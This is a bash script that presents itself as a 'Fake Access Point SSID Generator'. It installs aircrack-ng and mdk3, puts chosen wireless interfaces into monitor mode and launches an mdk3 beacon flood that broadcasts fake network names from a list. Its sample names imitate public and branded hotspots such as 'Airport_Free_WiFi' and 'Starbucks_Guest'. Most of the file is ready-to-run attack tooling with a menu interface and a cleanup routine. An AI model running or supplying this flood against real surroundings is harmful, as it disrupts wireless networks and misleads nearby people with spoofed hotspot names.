#!/bin/bash

# Clear the screen
clear

# Banner for the 1337'ish ness
cat << "BANNER"
                       __..--"".          .""--..__
                 _..-``       ][\        /[]       ``-.._
             _.-`           __/\ \      / /\__           `-._
          .-`     __..---```    \ \    / /    ```---..__     `-.
        .`  _.--``               \ \  / /               ``--._  `.
       / .-`                      \ \/ /                      `-. \
      /.`                          \/ /                          `.\
     |`                            / /\                            `|

  FAKE ACCESSPOINT SSID GENERATOR - FLOOD THE AIR WITH FALSE WIFI NAMES

BANNER

# Ensure the script is run as root
if [ "$EUID" -ne 0 ]; then
  echo "This script must be run as root. Please use sudo."
  exit 1
fi

# Function to check and install dependencies
check_dep() {
    local cmd=$1
    local pkg=$2
    if ! command -v "$cmd" &> /dev/null; then
        printf "%-50s" "[+] Installing $pkg"
        if [ "$UPDATED" != "true" ]; then
            apt-get update -y > /dev/null 2>&1
            UPDATED="true"
        fi
        if apt-get install -y "$pkg" > /dev/null 2>&1; then
            echo "[OK]"
        else
            echo "[FAILED]"
            exit -1
        fi
    fi
}

# Check and install dependencies
check_dep airmon-ng aircrack-ng
check_dep mdk3 mdk3
check_dep dialog dialog
check_dep nmcli network-manager
check_dep iw iw

# Set Dialog colors to match Midnight Commander style
export DIALOGRC="/tmp/fake_ap_dialogrc"
cat << EOF > "$DIALOGRC"
use_shadow = OFF
use_colors = ON
screen_color = (CYAN,BLUE,ON)
dialog_color = (BLACK,WHITE,OFF)
title_color = (BLUE,WHITE,ON)
border_color = (WHITE,BLUE,ON)
button_active_color = (WHITE,BLUE,ON)
button_inactive_color = (BLACK,WHITE,OFF)
EOF

# SSID Directory Configuration
SCRIPT_DIR="$( cd "$( dirname "${BASH_SOURCE[0]}" )" &> /dev/null && pwd )"
SSID_DIR="$SCRIPT_DIR/ssid_lists"

if [ ! -d "$SSID_DIR" ]; then
    mkdir -p "$SSID_DIR"
fi

# Create dummy file if directory is empty
if [ -z "$(ls -A "$SSID_DIR")" ]; then
    cat << EOF > "$SSID_DIR/dummy_ssids.txt"
Free Public WiFi
Airport_Free_WiFi
Starbucks_Guest
Home_Network_Ext
1337_HOTSPOT
EOF
fi

# Selected interfaces array for cleanup
SELECTED_INTERFACES=()
# Store original managed state: "iface:state"
declare -A PREV_MANAGED_STATE

# Cleanup function
cleanup() {
    echo -e "\n\n[+] Cleaning up..."
    # Stop mdk3 if running
    killall mdk3 2>/dev/null

    # Restore interfaces
    for iface in "${SELECTED_INTERFACES[@]}"; do
        echo "[+] Stopping monitor mode and restoring $iface..."
        # Try common monitor interface names
        airmon-ng stop "${iface}mon" >/dev/null 2>&1
        airmon-ng stop "$iface" >/dev/null 2>&1

        # Restore NetworkManager management
        if [ "${PREV_MANAGED_STATE[$iface]}" == "yes" ]; then
            echo "[+] Restoring $iface to managed mode in NetworkManager..."
            nmcli device set "$iface" managed yes >/dev/null 2>&1
        fi
    done

    echo "[+] Cleanup complete. Exiting."
    rm -f "$DIALOGRC"
    exit
}

trap cleanup SIGINT SIGTERM

# Detect wireless interfaces
get_wireless_interfaces() {
    local interfaces=$(iw dev | awk '$1=="Interface"{print $2}')
    local filtered=""
    for iface in $interfaces; do
        case $iface in
            eth*|lo*|wwan*|docker*|vboxnet*|br-*) continue ;;
            *) filtered="$filtered $iface" ;;
        esac
    done
    echo $filtered
}

# Main UI Logic
show_menu() {
    local state="iface_select"
    local selected_file=""
    local ifaces=($(get_wireless_interfaces))

    # Initialize checklist states
    declare -A iface_states
    local all_selected="off"
    local prev_all_state="off"
    for i in "${ifaces[@]}"; do iface_states[$i]="off"; done

    while true; do
        case $state in
            iface_select)
                local iface_list=()
                iface_list+=("ALL" "Select/Deselect all interfaces" "$all_selected")
                for i in "${ifaces[@]}"; do
                    iface_list+=("$i" "Wireless Interface" "${iface_states[$i]}")
                done

                exec 3>&1
                local selection=$(dialog --backtitle "Fake Access Point SSID Generator" \
                    --title " Interface Selection " \
                    --cancel-label "Exit" \
                    --checklist "Select wireless interfaces (Space to toggle, Enter to confirm):" 15 60 8 \
                    "${iface_list[@]}" 2>&1 1>&3)
                local exit_status=$?
                exec 3>&-

                # Handle Escape (255) or Exit/Cancel (1)
                if [ $exit_status -eq 255 ] || [ $exit_status -eq 1 ]; then
                    clear; rm -f "$DIALOGRC"; exit 0
                fi

                # Parse selection
                read -ra selected_tags <<< "${selection//\"/}"

                has_tag() { local t; for t in "${selected_tags[@]}"; do [[ "$t" == "$1" ]] && return 0; done; return 1; }

                local now_all_tag="off"
                if has_tag "ALL"; then now_all_tag="on"; fi

                # Check for "ALL" toggle logic
                if [[ "$now_all_tag" == "on" && "$prev_all_state" == "off" ]]; then
                    # Toggled ALL ON
                    for i in "${ifaces[@]}"; do iface_states[$i]="on"; done
                    all_selected="on"
                    prev_all_state="on"
                    continue
                elif [[ "$now_all_tag" == "off" && "$prev_all_state" == "on" ]]; then
                    # Toggled ALL OFF
                    for i in "${ifaces[@]}"; do iface_states[$i]="off"; done
                    all_selected="off"
                    prev_all_state="off"
                    continue
                fi

                # Manual card selection/deselection
                local selected_count=0
                for i in "${ifaces[@]}"; do
                    if has_tag "$i"; then
                        iface_states[$i]="on"
                        ((selected_count++))
                    else
                        iface_states[$i]="off"
                    fi
                done

                # Sync ALL state based on manual selection
                if [[ "$selected_count" -lt "${#ifaces[@]}" ]]; then
                    if [[ "$all_selected" == "on" ]]; then
                        all_selected="off"; prev_all_state="off"; continue
                    fi
                    all_selected="off"; prev_all_state="off"
                elif [[ "$selected_count" -eq "${#ifaces[@]}" && "${#ifaces[@]}" -gt 0 ]]; then
                    if [[ "$all_selected" == "off" ]]; then
                        all_selected="on"; prev_all_state="on"; continue
                    fi
                    all_selected="on"; prev_all_state="on"
                fi

                # Proceed if something is selected
                SELECTED_INTERFACES=()
                for i in "${ifaces[@]}"; do
                    if [ "${iface_states[$i]}" == "on" ]; then SELECTED_INTERFACES+=("$i"); fi
                done

                if [ ${#SELECTED_INTERFACES[@]} -eq 0 ]; then
                    dialog --title " Error " --msgbox "No interface selected!" 6 40
                else
                    state="ssid_select"
                fi
                ;;

            ssid_select)
                local files=($(ls "$SSID_DIR"))
                local file_list=()
                for file in "${files[@]}"; do
                    file_list+=("$file" "SSID List File")
                done

                exec 3>&1
                selected_file=$(dialog --backtitle "Fake Access Point SSID Generator" \
                    --title " SSID Category Selection " \
                    --cancel-label "Back" \
                    --menu "Choose a file containing SSID names:" 15 60 8 \
                    "${file_list[@]}" 2>&1 1>&3)
                local exit_status=$?
                exec 3>&-

                if [ $exit_status -eq 255 ] || [ $exit_status -eq 1 ]; then
                    state="iface_select"
                else
                    state="confirm"
                fi
                ;;

            confirm)
                dialog --backtitle "Fake Access Point SSID Generator" \
                    --title " Confirmation " \
                    --yes-label "RUN" --no-label "Back" \
                    --yesno "Ready to start the attack on interfaces: ${SELECTED_INTERFACES[*]}\nUsing SSID file: $selected_file\n\nDo you want to RUN?" 12 60
                local exit_status=$?

                if [ $exit_status -eq 0 ]; then
                    run_attack "$selected_file"
                elif [ $exit_status -eq 255 ] || [ $exit_status -eq 1 ]; then
                    state="ssid_select"
                fi
                ;;
        esac
    done
}

run_attack() {
    local ssid_file="$SSID_DIR/$1"
    clear
    echo "================================================================"
    echo "  ATTACK STARTED - Press Ctrl+C to stop and cleanup"
    echo "================================================================"
    echo "SSID File  : $ssid_file"
    echo "Interfaces : ${SELECTED_INTERFACES[*]}"
    echo "================================================================"

    for iface in "${SELECTED_INTERFACES[@]}"; do
        # Check current managed state
        local is_managed=$(nmcli -t -f GENERAL.MANAGED device show "$iface" 2>/dev/null | cut -d: -f2)
        PREV_MANAGED_STATE["$iface"]="$is_managed"

        echo "[+] Setting $iface to unmanaged mode in NetworkManager..."
        nmcli device set "$iface" managed no >/dev/null 2>&1

        echo "[+] Starting monitor mode on $iface..."
        local airmon_out=$(airmon-ng start "$iface" 2>&1)

        local mon_iface=$(echo "$airmon_out" | grep -oE "monitor mode enabled on [a-zA-Z0-9]+" | awk '{print $NF}')
        if [ -z "$mon_iface" ]; then
            if ip link show "${iface}mon" > /dev/null 2>&1; then
                mon_iface="${iface}mon"
            else
                mon_iface=$iface
            fi
        fi

        echo "[+] Launching mdk3 on $mon_iface..."
        # Start mdk3 and verify it starts
        mdk3 "$mon_iface" b -h -c 1 -v "$ssid_file" > /tmp/mdk3_${mon_iface}.log 2>&1 &
        local mdk_pid=$!
        sleep 2

        if ps -p $mdk_pid > /dev/null; then
            echo "[OK] mdk3 is running on $mon_iface (PID: $mdk_pid)"
        else
            echo "[FAILED] mdk3 failed to start on $mon_iface"
            echo "Last error log from /tmp/mdk3_${mon_iface}.log:"
            tail -n 5 /tmp/mdk3_${mon_iface}.log 2>/dev/null
        fi
    done

    echo "================================================================"
    echo "  Flood is running... check your WiFi list on another device!"
    echo "================================================================"

    while true; do
        sleep 1
    done
}

show_menu
